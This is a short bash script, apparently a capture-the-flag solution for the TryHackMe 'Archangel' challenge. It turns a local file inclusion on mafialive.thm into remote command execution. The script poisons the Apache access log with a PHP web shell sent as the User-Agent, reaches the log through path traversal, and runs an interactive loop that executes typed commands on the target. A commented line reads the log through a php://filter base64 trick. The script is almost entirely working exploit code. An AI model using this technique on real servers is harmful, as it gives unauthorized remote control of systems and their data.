#!/usr/bin/env bash

# Apache2 Log Poisoning
# "Archangel" Challenge - TryHackMe
# Pedro Parmentier - HellHound

gC=$'\e[1;32m'
nC=$'\e[0m'
logurl="http://mafialive.thm/test.php?view=php://filter/convert.base64-encode/resource=/var/www/html/development_testing/..//..//..//..//..//..//var/log/apache2/access.log"

sig_int() {
    echo -e "\n Bye!"
    exit
}

trap sig_int SIGINT

while true; do

    cmd=""
    read -r -p "${gC} >> ${nC}" cmd
    curl -s \
        "http://mafialive.thm/test.php?view=/var/www/html/development_testing/..//..//..//..//..//..//var/log/apache2/access.log&cmd=${cmd}" \
        -A "<?php system(\$_GET['cmd'])?>" | grep "$cmd"

    #curl -s "$logurl" | grep 'button' -A2 | awk 'NR==2{print $1}' | base64 -d | tail -n3


done
